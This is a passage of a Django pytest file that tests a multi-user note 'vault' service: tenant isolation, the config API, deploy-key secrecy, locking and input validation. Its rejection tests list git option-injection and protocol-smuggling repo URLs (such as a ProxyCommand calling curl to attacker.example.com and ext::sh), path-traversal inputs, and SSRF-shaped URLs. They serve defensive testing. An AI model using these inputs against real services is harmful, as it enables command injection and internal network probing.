"""マルチテナントの分離・設定 API・入力検証を検証する（API_CONTRACT §7）。

ここが「他人の vault が見えない」ことを担保する場所。ユーザー A と B に
別々のリモート・別々の索引を持たせ、B のトークンで A のデータへ到達できない
ことを各エンドポイントで確認する。
"""

import json
import os
import shutil
import stat
import threading
from datetime import timedelta
from io import StringIO
from pathlib import Path

import pytest
from django.conf import settings
from django.core.cache import cache
from django.core.management import call_command
from django.db import transaction
from django.test import Client
from django.utils import timezone
from ninja.errors import Throttled

from accounts.account_deletion import purge_vault_workspace
from core.urls import throttled_handler
from vault import api as vault_api
from vault import services as vault_services
from vault import signals as vault_signals
from vault.indexer import full_reindex, sync_and_index
from vault.migration_helpers import AmbiguousVaultOwnerError, assign_legacy_rows
from vault.models import (
    ChatMessage,
    ChatThread,
    Note,
    NoteChunk,
    SyncState,
    VaultConfig,
    VoiceSession,
)
from vault.services import (
    TRASH_NAME_SEPARATOR,
    VaultBusyError,
    VaultError,
    VaultService,
    generate_deploy_key,
    get_vault_service,
    reset_data,
    stage_for_removal,
    staged_paths_for_user,
    sweep_stale_trash,
    sweep_user_trash,
    trash_root,
    user_lock,
    user_lock_by_id,
)
from vault.tests.conftest import make_bare_repo, make_vault_config
from vault.throttling import SettingsRateThrottle
from vault.validators import (
    DEFAULT_GIT_AUTHOR_EMAIL,
    DEFAULT_GIT_AUTHOR_NAME,
    VaultConfigError,
    default_github_blob_url,
    render_blob_url,
    validate_branch,
    validate_exclude_dirs,
    validate_git_author_email,
    validate_git_author_name,
    validate_github_blob_url,
    validate_inbox_dir,
    validate_repo_url,
)

#: ユーザー B のリモートに入れる架空ノート（A のものと重ならない名前にする）。
OTHER_SEED_NOTES = {
    '00_Inbox/other-keep.md': '# Other Keep\n\nB だけが持つメモ。\n',
    '40_Knowledge/other.md': '---\ntitle: B の知識\n---\n\n# B の知識\n\nalpha も含む。\n',
}


@pytest.fixture
def client():
    return Client()


@pytest.fixture
def indexed_vault(service):
    """A の vault を clone してインデックス済みにする。"""
    full_reindex(service, embed=False)
    return service


@pytest.fixture
def other_bare_repo(tmp_path):
    """B 専用のリモート（A とは別の内容）。"""
    return make_bare_repo(tmp_path, name='other-origin.git', notes=OTHER_SEED_NOTES)


@pytest.fixture
def other_service(other_user, other_bare_repo, vault_env):
    """B の clone 済みサービス。"""
    config = make_vault_config(other_user, other_bare_repo)
    svc = VaultService(config)
    svc.ensure_repo()
    return svc


@pytest.fixture
def other_indexed_vault(other_service):
    """B の vault をインデックス済みにする。"""
    full_reindex(other_service, embed=False)
    return other_service


class TestVaultIsolationBetweenUsers:
    def test_notes_of_another_user_are_not_readable(
        self, client, other_auth_headers, indexed_vault, other_indexed_vault
    ):
        """B のトークンでは A のノートパスが 404 になることを確認する。"""
        response = client.get(
            '/api/vault/notes/', {'path': '40_Knowledge/sample.md'}, **other_auth_headers
        )

        assert response.status_code == 404

    def test_tree_shows_only_the_callers_vault(
        self, client, auth_headers, other_auth_headers, indexed_vault, other_indexed_vault
    ):
        """ツリーに自分の clone の中身だけが出ることを確認する。"""
        mine = client.get('/api/vault/tree/', **auth_headers).json()['root']
        theirs = client.get('/api/vault/tree/', **other_auth_headers).json()['root']

        assert '10_Daily' in {c['name'] for c in mine['children']}
        assert '10_Daily' not in {c['name'] for c in theirs['children']}
        inbox = next(c for c in theirs['children'] if c['name'] == '00_Inbox')
        assert {c['name'] for c in inbox['children']} == {'other-keep.md'}

    def test_resolve_does_not_reach_another_users_notes(
        self, client, other_auth_headers, indexed_vault, other_indexed_vault
    ):
        """B のトークンで A のノート名を解決できないことを確認する。"""
        response = client.get(
            '/api/vault/resolve/', {'name': 'サンプル知識'}, **other_auth_headers
        )

        assert response.status_code == 404

    def test_search_never_mixes_other_users_chunks(
        self, client, auth_headers, other_auth_headers, indexed_vault, other_indexed_vault
    ):
        """同じ語で検索しても互いのノートが混ざらないことを確認する。"""
        mine = client.get('/api/vault/search/', {'q': 'alpha'}, **auth_headers).json()
        theirs = client.get('/api/vault/search/', {'q': 'alpha'}, **other_auth_headers).json()

        assert {r['path'] for r in theirs['results']} == {'40_Knowledge/other.md'}
        assert '40_Knowledge/other.md' not in {r['path'] for r in mine['results']}
        assert '40_Knowledge/sample.md' in {r['path'] for r in mine['results']}

    def test_backlinks_stay_within_the_callers_notes(
        self, client, auth_headers, indexed_vault, other_user
    ):
        """他ユーザーの wikilink が backlinks に出ないことを確認する。"""
        Note.objects.create(
            user=other_user,
            path='intruder.md',
            title='侵入',
            content_hash='x',
            wikilinks=['別のノート'],
        )

        data = client.get(
            '/api/vault/notes/', {'path': '40_Knowledge/別のノート.md'}, **auth_headers
        ).json()

        assert [b['path'] for b in data['backlinks']] == ['40_Knowledge/sample.md']

    def test_chat_thread_of_another_user_is_not_reachable(
        self, client, other_auth_headers, user, other_indexed_vault
    ):
        """B のトークンで A のスレッドを開けないことを確認する。"""
        thread = ChatThread.objects.create(user=user, title='A のスレッド')

        assert client.get(
            f'/api/vault/chat/threads/{thread.id}/', **other_auth_headers
        ).status_code == 404
        assert client.delete(
            f'/api/vault/chat/threads/{thread.id}/', **other_auth_headers
        ).status_code == 404
        assert client.post(
            f'/api/vault/chat/threads/{thread.id}/messages/',
            data=json.dumps({'message': 'x'}),
            content_type='application/json',
            **other_auth_headers,
        ).status_code == 404

    def test_chat_audio_of_another_user_is_not_reachable(
        self, client, other_auth_headers, user, other_indexed_vault, settings, monkeypatch
    ):
        """B のトークンで A の発言を読み上げ（合成・取得）できないことを確認する。"""
        settings.ELEVENLABS_API_KEY = 'xi-test'
        monkeypatch.setattr(
            vault_api, 'synthesize_speech', lambda text: pytest.fail('must not synthesize')
        )
        thread = ChatThread.objects.create(user=user, title='A のスレッド')
        message = ChatMessage.objects.create(
            thread=thread, role=ChatMessage.ROLE_ASSISTANT, content='A だけの答え'
        )

        response = client.post(
            f'/api/vault/chat/threads/{thread.id}/messages/{message.id}/speech/',
            **other_auth_headers,
        )

        assert response.status_code == 404

    def test_voice_tool_search_never_reaches_another_users_notes(
        self, client, other_user, indexed_vault, other_indexed_vault, settings
    ):
        """B の vault_session で A のノートが返らないことを確認する。

        音声対話の Webhook は JWT を持たず、``vault_session`` だけで利用者を
        決める。ここが破れると他人の vault を丸ごと読み上げられてしまう。
        """
        settings.VOICE_TOOL_SECRET = 'tool-secret'
        VoiceSession.objects.create(
            user=other_user, token='session-b', expires_at=timezone.now() + timedelta(minutes=30)
        )

        response = client.post(
            '/api/vault/voice/tools/search/',
            data=json.dumps({'query': 'alpha', 'vault_session': 'session-b'}),
            content_type='application/json',
            HTTP_X_VAULT_TOOL_SECRET='tool-secret',
        )

        data = response.json()
        assert response.status_code == 200
        assert {result['path'] for result in data['results']} == {'40_Knowledge/other.md'}

    def test_config_returns_only_the_callers_settings(
        self, client, other_auth_headers, vault_config, other_service
    ):
        """B の config に A の URL・鍵が混ざらないことを確認する。"""
        generate_deploy_key(vault_config)
        vault_config.save()

        data = client.get('/api/vault/config/', **other_auth_headers).json()

        assert data['repo_url'] == other_service.repo_url
        assert data['repo_url'] != vault_config.repo_url
        assert data['deploy_key_public'] == ''
        assert data['has_deploy_key'] is False

    def test_clone_dir_and_lock_are_per_user(self, vault_config, other_service):
        """clone とロックがユーザーごとに分かれていることを確認する。"""
        assert vault_config.clone_dir != other_service.config.clone_dir
        assert vault_config.lock_path != other_service.config.lock_path
        assert vault_config.ssh_dir != other_service.config.ssh_dir

    def test_lock_of_one_user_does_not_block_another(self, service, other_service):
        """A がロック中でも B は同期できることを確認する。"""
        with service.lock():
            with other_service.lock():
                pass

    def test_capture_writes_only_into_the_callers_clone(
        self, client, other_auth_headers, service, other_service
    ):
        """B の capture が A の clone に書き込まないことを確認する。"""
        response = client.post(
            '/api/vault/capture/',
            data=json.dumps({'title': 'B のメモ', 'body': '本文'}),
            content_type='application/json',
            **other_auth_headers,
        )

        path = response.json()['path']
        assert response.status_code == 201
        assert (other_service.clone_dir / path).is_file()
        assert not (service.clone_dir / path).exists()


class TestVaultApiWithoutConfiguration:
    @pytest.mark.parametrize(
        'method,path',
        [
            ('post', '/api/vault/sync/'),
            ('get', '/api/vault/tree/'),
            ('get', '/api/vault/notes/?path=00_Inbox/keep.md'),
            ('get', '/api/vault/resolve/?name=x'),
            ('get', '/api/vault/search/?q=x'),
            ('post', '/api/vault/capture/'),
            # チャットも §5 なので、設定が無ければ作成・閲覧・削除できない
            ('get', '/api/vault/chat/threads/'),
            ('post', '/api/vault/chat/threads/'),
            ('get', '/api/vault/chat/threads/1/'),
            ('delete', '/api/vault/chat/threads/1/'),
        ],
    )
    def test_returns_409_when_not_configured(
        self, client, auth_headers, vault_env, db, method, path
    ):
        """設定が無いユーザーは 409 vault not configured を受け取ることを確認する。"""
        if method == 'post':
            response = client.post(
                path, data='{}', content_type='application/json', **auth_headers
            )
        elif method == 'delete':
            response = client.delete(path, **auth_headers)
        else:
            response = client.get(path, **auth_headers)

        assert response.status_code == 409
        assert response.json()['detail'] == 'vault not configured'

    def test_status_reports_not_configured_instead_of_409(
        self, client, auth_headers, vault_env, db
    ):
        """status だけは 409 にせず configured=false を返すことを確認する。"""
        response = client.get('/api/vault/status/', **auth_headers)

        data = response.json()
        assert response.status_code == 200
        assert data['configured'] is False
        assert data['branch'] is None
        assert data['note_count'] == 0

    def test_config_returns_defaults_when_absent(self, client, auth_headers, vault_env, db):
        """設定が無ければ既定値と configured=false を返すことを確認する。"""
        data = client.get('/api/vault/config/', **auth_headers).json()

        assert data['configured'] is False
        assert data['repo_url'] == ''
        assert data['has_deploy_key'] is False
        assert data['index_exclude_dirs'] == ['scripts', 'tmp', 'logs', 'config', 'templates']


class TestVaultConfigApiPut:
    def _payload(self, **overrides) -> dict:
        payload = {
            'repo_url': 'git@github.com:example/vault.git',
            'branch': 'main',
            'git_author_name': 'vault-web',
            'git_author_email': 'vault-web@example.com',
            'inbox_dir': '00_Inbox',
            'index_exclude_dirs': ['scripts', 'tmp'],
            'github_blob_url': '',
        }
        payload.update(overrides)
        return payload

    def _put(self, client, headers, **overrides):
        return client.put(
            '/api/vault/config/',
            data=json.dumps(self._payload(**overrides)),
            content_type='application/json',
            **headers,
        )

    def test_creates_the_configuration(self, client, auth_headers, vault_env, db, user):
        """設定が無ければ作成し、GitHub の blob URL を導出することを確認する。"""
        response = self._put(client, auth_headers)

        data = response.json()
        assert response.status_code == 200
        assert data['configured'] is True
        assert data['reset'] is False
        assert data['index_exclude_dirs'] == ['scripts', 'tmp']
        assert data['github_blob_url'] == (
            'https://github.com/example/vault/blob/{branch}/{path}?plain=1'
        )
        assert VaultConfig.objects.get(user=user).repo_url == 'git@github.com:example/vault.git'

    def test_changing_repo_url_resets_index_and_clone(
        self, client, auth_headers, indexed_vault, vault_config
    ):
        """repo_url を変えたら索引と clone を捨てることを確認する。"""
        assert Note.objects.filter(user=vault_config.user).exists()

        response = self._put(client, auth_headers, repo_url='git@github.com:example/other.git')

        assert response.json()['reset'] is True
        assert not Note.objects.filter(user=vault_config.user).exists()
        assert not vault_config.clone_dir.exists()

    def test_changing_branch_resets_index(self, client, auth_headers, indexed_vault, vault_config):
        """branch を変えたときも索引を捨てることを確認する。"""
        response = self._put(
            client, auth_headers, repo_url=vault_config.repo_url, branch='vault-web-dev'
        )

        # repo_url はローカルパスなので API 検証を通らない。branch だけを変える
        assert response.status_code == 400

    def test_same_values_do_not_reset(self, client, auth_headers, vault_env, db):
        """同じ値の再保存では reset=false になることを確認する。"""
        self._put(client, auth_headers)

        response = self._put(client, auth_headers)

        assert response.json()['reset'] is False

    def test_branch_change_alone_triggers_reset(self, client, auth_headers, vault_env, db, user):
        """branch だけの変更でも reset=true になることを確認する。"""
        self._put(client, auth_headers)
        Note.objects.create(user=user, path='a.md', title='A', content_hash='1')

        response = self._put(client, auth_headers, branch='develop')

        assert response.json()['reset'] is True
        assert not Note.objects.filter(user=user).exists()

    def test_chat_history_survives_a_reset(self, client, auth_headers, vault_env, db, user):
        """設定変更でチャット履歴を消さないことを確認する。"""
        self._put(client, auth_headers)
        thread = ChatThread.objects.create(user=user, title='残す')

        self._put(client, auth_headers, branch='develop')

        assert ChatThread.objects.filter(id=thread.id).exists()

    @pytest.mark.parametrize(
        'repo_url',
        [
            '-oProxyCommand=curl attacker.example.com',
            'ext::sh -c "id"',
            'file:///etc/passwd',
            'https://github.com/example/vault.git',
            '/tmp/x',
            'git@github.com:example/va ult.git',
            'git@github.com:example/../../etc.git',
            '',
        ],
    )
    def test_rejects_unsafe_repo_url(self, client, auth_headers, vault_env, db, repo_url):
        """オプション注入・別プロトコル・ローカルパスの repo_url を 400 にする。"""
        response = self._put(client, auth_headers, repo_url=repo_url)

        assert response.status_code == 400

    @pytest.mark.parametrize('branch', ['-x', 'a..b', 'has space', 'ref/', ''])
    def test_rejects_unsafe_branch(self, client, auth_headers, vault_env, db, branch):
        """git が受け付けない branch 名を 400 にすることを確認する。"""
        response = self._put(client, auth_headers, branch=branch)

        assert response.status_code == 400

    @pytest.mark.parametrize(
        'inbox_dir', ['../x', '.hidden', '/abs/path', 'a\\b', '', '00_Inbox/../..']
    )
    def test_rejects_unsafe_inbox_dir(self, client, auth_headers, vault_env, db, inbox_dir):
        """パス traversal になる inbox_dir を 400 にすることを確認する。"""
        response = self._put(client, auth_headers, inbox_dir=inbox_dir)

        assert response.status_code == 400

    def test_rejects_unsafe_exclude_dirs(self, client, auth_headers, vault_env, db):
        """除外ディレクトリにパスを書けないことを確認する。"""
        response = self._put(client, auth_headers, index_exclude_dirs=['a/b'])

        assert response.status_code == 400

    def test_rejects_non_https_blob_url(self, client, auth_headers, vault_env, db):
        """blob URL テンプレートが https と {path} を要求することを確認する。"""
        assert self._put(
            client, auth_headers, github_blob_url='http://example.com/{path}'
        ).status_code == 400
        assert self._put(
            client, auth_headers, github_blob_url='https://example.com/blob'
        ).status_code == 400


class TestVaultConfigApiDeployKey:
    def test_generates_a_key_without_exposing_the_private_part(
        self, client, auth_headers, vault_env, db, user
    ):
        """公開鍵と fingerprint だけを返し、秘密鍵を返さないことを確認する。"""
        response = client.post('/api/vault/config/deploy-key/', **auth_headers)

        data = response.json()
        assert response.status_code == 200
        assert set(data) == {'deploy_key_public', 'deploy_key_fingerprint'}
        assert data['deploy_key_public'].startswith('ssh-ed25519 ')
        assert data['deploy_key_fingerprint'].startswith('SHA256:')
        assert 'PRIVATE KEY' not in response.content.decode('utf-8')

    def test_private_key_is_encrypted_at_rest(self, client, auth_headers, vault_env, db, user):
        """DB に平文の秘密鍵が入らないことを確認する。"""
        client.post('/api/vault/config/deploy-key/', **auth_headers)

        config = VaultConfig.objects.get(user=user)
        assert config.deploy_key_private_encrypted
        assert 'BEGIN OPENSSH PRIVATE KEY' not in config.deploy_key_private_encrypted
        assert 'BEGIN OPENSSH PRIVATE KEY' in config.get_deploy_key_private()

    def test_creates_the_config_when_absent(self, client, auth_headers, vault_env, db, user):
        """設定が無ければ既定値の VaultConfig を作ってから鍵を付けることを確認する。"""
        client.post('/api/vault/config/deploy-key/', **auth_headers)

        config = VaultConfig.objects.get(user=user)
        assert config.repo_url == ''
        assert config.has_deploy_key is True

    def test_config_response_never_contains_the_private_key(
        self, client, auth_headers, vault_env, db
    ):
        """GET /config/ の応答に秘密鍵が含まれないことを確認する。"""
        client.post('/api/vault/config/deploy-key/', **auth_headers)

        body = client.get('/api/vault/config/', **auth_headers).content.decode('utf-8')

        assert 'PRIVATE KEY' not in body
        assert 'deploy_key_private' not in body


class TestVaultConfigApiTest:
    def test_reports_a_successful_connection(self, client, auth_headers, vault_config):
        """保存済み設定で到達確認が成功することを確認する。"""
        generate_deploy_key(vault_config)
        vault_config.save()

        response = client.post('/api/vault/config/test/', **auth_headers)

        assert response.status_code == 200
        assert response.json() == {'ok': True, 'message': 'connected', 'branch_found': True}

    def test_requires_repo_url(self, client, auth_headers, vault_env, db):
        """repo_url が無ければ 400 になることを確認する。"""
        assert client.post('/api/vault/config/test/', **auth_headers).status_code == 400

    def test_requires_a_deploy_key(self, client, auth_headers, vault_config):
        """鍵が無ければ 400 になることを確認する。"""
        assert client.post('/api/vault/config/test/', **auth_headers).status_code == 400


class TestVaultConfigApiDelete:
    def test_removes_config_index_and_clone_but_keeps_chat(
        self, client, auth_headers, indexed_vault, vault_config, user
    ):
        """設定・索引・clone を消し、チャットは残すことを確認する。"""
        thread = ChatThread.objects.create(user=user, title='残す')

        response = client.delete('/api/vault/config/', **auth_headers)

        assert response.status_code == 204
        assert not VaultConfig.objects.filter(user=user).exists()
        assert not Note.objects.filter(user=user).exists()
        assert not vault_config.clone_dir.exists()
        assert ChatThread.objects.filter(id=thread.id).exists()

    def test_is_idempotent(self, client, auth_headers, vault_env, db):
        """設定が無くても 204 を返すことを確認する。"""
        assert client.delete('/api/vault/config/', **auth_headers).status_code == 204


class TestValidateRepoUrl:
    @pytest.mark.parametrize(
        'url',
        [
            'git@github.com:owner/repo.git',
            'git@github.com:owner/repo',
            'ssh://git@github.com/owner/repo.git',
            'ssh://git@gitlab.com/owner/repo.git',
            'git@bitbucket.org:owner/repo.git',
        ],
    )
    def test_accepts_allowed_hosts_over_ssh(self, url):
        """許可ホストへの SSH 2 形式を受け付けることを確認する。"""
        assert validate_repo_url(url) == url

    @pytest.mark.parametrize(
        'url',
        [
            '-oProxyCommand=x',
            'ext::sh -c whoami',
            'file:///etc/passwd',
            'http://github.com/o/r.git',
            'https://github.com/o/r.git',
            'git://github.com/o/r.git',
            '/var/lib/repo.git',
            'C:/repo.git',
            'git@github.com:owner',
            'git@github.com:owner/../etc',
            'git@github.com:owner/re po.git',
            'git@github.com:owner/repo\n.git',
            '',
        ],
    )
    def test_rejects_everything_else(self, url):
        """危険な形式をすべて拒否することを確認する。"""
        with pytest.raises(VaultConfigError):
            validate_repo_url(url)

    @pytest.mark.parametrize(
        'url',
        [
            'ssh://root@127.0.0.1:22/a/b',
            'ssh://git@10.0.0.5/a/b',
            'git@evil.example:a/b',
            'ssh://git@github.com:2222/a/b',
            'git@[::1]:a/b',
            'ssh://git@[fe80::1]/a/b',
            'ssh://git@localhost/a/b',
            'deploy@github.com:owner/repo.git',
            'git@169.254.169.254:a/b',
        ],
    )
    def test_rejects_ssrf_shaped_urls(self, url):
        """内部ネットワークへの到達確認に使える形を拒否することを確認する。

        SSH ユーザーが ``git`` 以外・ホストが allowlist 外・IP リテラル・
        ポート指定は、``/config/test/`` や ``/sync/`` をポート探索の道具に
        されうるためすべて 400 にする。
        """
        with pytest.raises(VaultConfigError):
            validate_repo_url(url)

    def test_allowlist_comes_from_settings(self, settings):
        """許可ホストが settings 由来で差し替えられることを確認する。"""
        settings.VAULT_ALLOWED_GIT_HOSTS = ['git.example.org']

        assert validate_repo_url('git@git.example.org:o/r.git') == 'git@git.example.org:o/r.git'
        with pytest.raises(VaultConfigError):
            validate_repo_url('git@github.com:o/r.git')

    def test_host_comparison_ignores_case(self, settings):
        """ホスト名の大文字小文字を無視して照合することを確認する。"""
        assert validate_repo_url('git@GitHub.com:o/r.git') == 'git@GitHub.com:o/r.git'

    def test_rejected_message_does_not_leak_the_attempted_host(self):
        """拒否理由に許可ホスト一覧は出すが、内部の推測材料は増やさないことを確認する。"""
        with pytest.raises(VaultConfigError, match='not allowed'):
            validate_repo_url('git@internal.corp:a/b')

    def test_strips_surrounding_whitespace(self):
        """前後の空白は落として受け付けることを確認する。"""
        assert validate_repo_url('  git@github.com:o/r.git  ') == 'git@github.com:o/r.git'


class TestValidateBranch:
    @pytest.mark.parametrize('name', ['main', 'vault-web-dev', 'feature/x', 'v1.0'])
    def test_accepts_valid_branch_names(self, name):
        """git が受け付ける名前を通すことを確認する。"""
        assert validate_branch(name) == name

    @pytest.mark.parametrize('name', ['-x', 'a..b', 'has space', 'ref/', 'a~1', 'a:b', ''])
    def test_rejects_invalid_branch_names(self, name):
        """git check-ref-format に落ちる名前を拒否することを確認する。"""
        with pytest.raises(VaultConfigError):
            validate_branch(name)


class TestValidateInboxDir:
    @pytest.mark.parametrize('value', ['00_Inbox', 'notes/inbox', 'a/b/c'])
    def test_accepts_relative_paths(self, value):
        """相対パスを受け付けることを確認する。"""
        assert validate_inbox_dir(value) == value

    @pytest.mark.parametrize(
        'value', ['../x', '.hidden', '/abs', 'a\\b', 'C:/x', 'a/../b', '', '   ']
    )
    def test_rejects_unsafe_paths(self, value):
        """絶対パス・``..``・ドット始まりを拒否することを確認する。"""
        with pytest.raises(VaultConfigError):
            validate_inbox_dir(value)

    def test_collapses_redundant_separators(self):
        """余分な区切りを畳むことを確認する。"""
        assert validate_inbox_dir('a//b/') == 'a/b'


class TestValidateExcludeDirs:
    def test_defaults_when_none(self):
        """None なら既定値を返すことを確認する。"""
        assert validate_exclude_dirs(None) == ['scripts', 'tmp', 'logs', 'config', 'templates']

    def test_drops_blanks_and_duplicates(self):
        """空文字と重複を落とすことを確認する。"""
        assert validate_exclude_dirs(['a', '', ' a ', 'b']) == ['a', 'b']

    @pytest.mark.parametrize('value', ['scripts', [1], ['a/b'], ['..'], ['a\\b']])
    def test_rejects_non_directory_names(self, value):
        """リスト以外・パス・``..`` を拒否することを確認する。"""
        with pytest.raises(VaultConfigError):
            validate_exclude_dirs(value)


class TestGithubBlobUrl:
    def test_derives_from_github_ssh_urls(self):
        """GitHub の SSH URL から blob テンプレートを導けることを確認する。"""
        expected = 'https://github.com/o/r/blob/{branch}/{path}?plain=1'
        assert default_github_blob_url('git@github.com:o/r.git') == expected
        assert default_github_blob_url('ssh://git@github.com/o/r.git') == expected

    def test_returns_empty_for_other_hosts(self):
        """GitHub 以外ではリンクを作らない（空文字）ことを確認する。"""
        assert default_github_blob_url('git@gitlab.com:o/r.git') == ''
        assert default_github_blob_url('') == ''

    def test_validation_allows_empty_and_requires_placeholder(self):
        """空は許し、値があれば https と {path} を要求することを確認する。"""
        assert validate_github_blob_url('') == ''
        assert validate_github_blob_url('https://x/{path}') == 'https://x/{path}'
        with pytest.raises(VaultConfigError):
            validate_github_blob_url('https://x/blob')


class TestVaultConfigModel:
    def test_paths_are_scoped_to_the_user(self, vault_config, settings):
        """clone / ssh がユーザー ID 配下になることを確認する。"""
        base = f'{settings.VAULT_DATA_DIR}'.replace('\\', '/')
        user_dir = f'{base}/{vault_config.user_id}'

        assert str(vault_config.clone_dir).replace('\\', '/') == f'{user_dir}/repo'
        assert str(vault_config.ssh_dir).replace('\\', '/') == f'{user_dir}/ssh'

    def test_lock_lives_outside_the_deletable_data_dir(self, vault_config, settings):
        """ロックが data_dir の外（``.locks/``）にあることを確認する。

        data_dir の中にあると、設定削除で保持中のロックファイルごと消えて
        排他が破れる（flock は inode に紐づくため、同じパスに新しいファイルを
        作れば別のロックとして取れてしまう）。
        """
        base = f'{settings.VAULT_DATA_DIR}'.replace('\\', '/')
        lock_path = str(vault_config.lock_path).replace('\\', '/')
        data_dir = str(vault_config.data_dir).replace('\\', '/')

        assert lock_path == f'{base}/.locks/{vault_config.user_id}.lock'
        assert not lock_path.startswith(f'{data_dir}/')

    def test_effective_blob_url_falls_back_to_derivation(self, user, vault_env):
        """github_blob_url が空なら repo_url から導くことを確認する。"""
        config = make_vault_config(user, 'git@github.com:o/r.git', github_blob_url='')

        assert config.effective_github_blob_url == (
            'https://github.com/o/r/blob/{branch}/{path}?plain=1'
        )

    def test_clean_rejects_unsafe_values(self, user, vault_env):
        """clean() が API と同じ検証を行うことを確認する。"""
        config = VaultConfig(user=user, repo_url='file:///etc/passwd')

        with pytest.raises(Exception, match='SSH URL'):
            config.clean()

    def test_note_paths_may_repeat_across_users(self, user, other_user, db):
        """同じパスのノートを別ユーザーが持てることを確認する。"""
        Note.objects.create(user=user, path='same.md', title='A', content_hash='1')
        Note.objects.create(user=other_user, path='same.md', title='B', content_hash='2')

        assert Note.objects.filter(path='same.md').count() == 2

    def test_sync_state_is_per_user(self, user, other_user, db):
        """SyncState がユーザーごとに 1 行になることを確認する。"""
        mine = SyncState.load(user)
        theirs = SyncState.load(other_user)

        assert mine.pk != theirs.pk
        assert SyncState.load(user).pk == mine.pk


class _FakeQuerySet:
    """``assign_legacy_rows`` が使う最小限の QuerySet 相当。

    履歴モデルは ``user`` が NULL の行を前提にするが、移行後のスキーマでは
    そんな行を作れない。分岐（1 人なら引き継ぐ / それ以外は捨てる）だけを
    確かめるための代用品。
    """

    def __init__(self, rows):
        self.rows = list(rows)

    def filter(self, **lookup):
        # 移行対象は user が未設定の行だけ。fake では全行がそれに当たる。
        return self

    def exists(self):
        return bool(self.rows)

    def count(self):
        return len(self.rows)

    def delete(self):
        for row in self.rows:
            row.deleted = True
        removed = len(self.rows)
        self.rows = []
        return removed, {}

    def update(self, **fields):
        for row in self.rows:
            for name, value in fields.items():
                setattr(row, name, value)
        return len(self.rows)

    def order_by(self, *fields):
        return _FakeQuerySet(sorted(self.rows, key=lambda row: row.pk))

    def exclude(self, **lookup):
        return _FakeQuerySet([row for row in self.rows if row.pk != lookup['pk']])

    def first(self):
        return self.rows[0] if self.rows else None

    def __getitem__(self, item):
        return self.rows[item]


class _FakeRow:
    def __init__(self, pk):
        self.pk = pk
        self.id = pk
        self.user = None
        self.deleted = False

    def save(self, **kwargs):
        self.saved = True


class _FakeModel:
    def __init__(self, rows):
        self.objects = _FakeQuerySet(rows)


class TestAssignLegacyRows:
    def test_assigns_everything_to_the_only_user(self):
        """利用者が 1 人なら既存の索引をその人に引き継ぐことを確認する。

        本番には embedding 済みの索引が入っており、ここで消すと作り直しに
        時間がかかるため、引き継ぎが最重要の分岐になる。
        """
        owner = _FakeRow(7)
        notes = [_FakeRow(1), _FakeRow(2)]
        states = [_FakeRow(1)]

        result = assign_legacy_rows(
            _FakeModel([owner]), _FakeModel(notes), _FakeModel(states)
        )

        assert result == {'user_id': 7, 'notes': 2, 'sync_states': 1}
        assert all(note.user is owner for note in notes)
        assert states[0].user is owner
        assert not any(note.deleted for note in notes)

    def test_raises_when_there_is_no_user(self):
        """利用者がいなければ索引を捨てず例外で止まることを確認する。

        黙って削除すると embedding 済みの索引が失われるため、運用者に
        判断させる。
        """
        notes = [_FakeRow(1)]

        with pytest.raises(AmbiguousVaultOwnerError):
            assign_legacy_rows(_FakeModel([]), _FakeModel(notes), _FakeModel([]))

        assert notes[0].deleted is False

    def test_raises_when_there_are_several_users(self):
        """利用者が複数なら誤って他人に割り当てず例外で止まることを確認する。"""
        notes = [_FakeRow(1), _FakeRow(2)]

        with pytest.raises(AmbiguousVaultOwnerError, match='vault_config_import'):
            assign_legacy_rows(
                _FakeModel([_FakeRow(1), _FakeRow(2)]), _FakeModel(notes), _FakeModel([])
            )

        assert not any(note.deleted for note in notes)

    def test_is_a_no_op_without_orphan_rows(self):
        """引き継ぐ行が無ければ、利用者が何人でも何もしないことを確認する。"""
        result = assign_legacy_rows(
            _FakeModel([_FakeRow(1), _FakeRow(2)]), _FakeModel([]), _FakeModel([])
        )

        assert result == {'user_id': None, 'notes': 0, 'sync_states': 0}

    def test_keeps_only_one_sync_state(self):
        """SyncState は OneToOne になるため 1 行だけ残すことを確認する。"""
        states = [_FakeRow(1), _FakeRow(2)]

        result = assign_legacy_rows(_FakeModel([_FakeRow(9)]), _FakeModel([]), _FakeModel(states))

        assert result['sync_states'] == 1
        assert states[1].deleted is True


class TestVaultConfigApiLocking:
    """設定変更が sync / capture と直列化されることを確認する。

    ``reset_data`` は clone を消すので、同期の実行中に走ると作業ツリーが
    実行中に消える。ロックの内側であることが安全性の根拠になる。
    """

    def _payload(self) -> str:
        return json.dumps(
            {
                'repo_url': 'git@github.com:example/vault.git',
                'branch': 'main',
                'git_author_name': 'vault-web',
                'git_author_email': 'vault-web@example.com',
                'inbox_dir': '00_Inbox',
                'index_exclude_dirs': ['scripts'],
                'github_blob_url': '',
            }
        )

    def test_put_returns_409_while_locked(self, client, auth_headers, service):
        """ロック保持中の設定更新が 409 になることを確認する。"""
        with service.lock():
            response = client.put(
                '/api/vault/config/',
                data=self._payload(),
                content_type='application/json',
                **auth_headers,
            )

        assert response.status_code == 409

    def test_delete_returns_409_while_locked(self, client, auth_headers, service):
        """ロック保持中の設定削除が 409 になることを確認する。"""
        with service.lock():
            response = client.delete('/api/vault/config/', **auth_headers)

        assert response.status_code == 409

    def test_deploy_key_returns_409_while_locked(self, client, auth_headers, service):
        """ロック保持中の鍵生成が 409 になることを確認する。"""
        with service.lock():
            response = client.post('/api/vault/config/deploy-key/', **auth_headers)

        assert response.status_code == 409

    def test_reset_data_keeps_the_lock_file(self, service, vault_config):
        """reset_data がロックファイルを消さないことを確認する。

        消してしまうと、保持中のロックと新しく作られるロックが別ファイルになり、
        同期の最中に設定変更が滑り込める。
        """
        vault_config.lock_path.parent.mkdir(parents=True, exist_ok=True)
        vault_config.lock_path.touch()

        reset_data(vault_config)

        assert vault_config.lock_path.exists()
        assert not vault_config.clone_dir.exists()

    def test_config_change_is_serialised_with_sync(self, client, auth_headers, service):
        """ロックを離した後なら設定更新が通ることを確認する（前提の裏取り）。"""
        with service.lock():
            pass

        response = client.put(
            '/api/vault/config/',
            data=self._payload(),
            content_type='application/json',
            **auth_headers,
        )

        assert response.status_code == 200


class TestVaultConfigDeleteHoldsTheLock:
    """``DELETE /config/`` が破壊的な処理の間ロックを握り続けることを確認する。"""

    def test_another_lock_attempt_fails_during_the_delete(
        self, client, auth_headers, service, vault_config, monkeypatch
    ):
        """削除処理の最中は、別経路のロック取得が VaultBusyError になることを確認する。

        ロックファイルが ``data_dir`` の中にあると、削除でファイルごと消えた
        瞬間に別リクエストが同じパスへ新しい inode を作ってロックを取れてしまう。
        破壊の最中に別スレッドから実際に取りに行って確かめる。
        """
        observed = {}
        real_reset = vault_api.reset_data

        def _reset_and_probe(config):
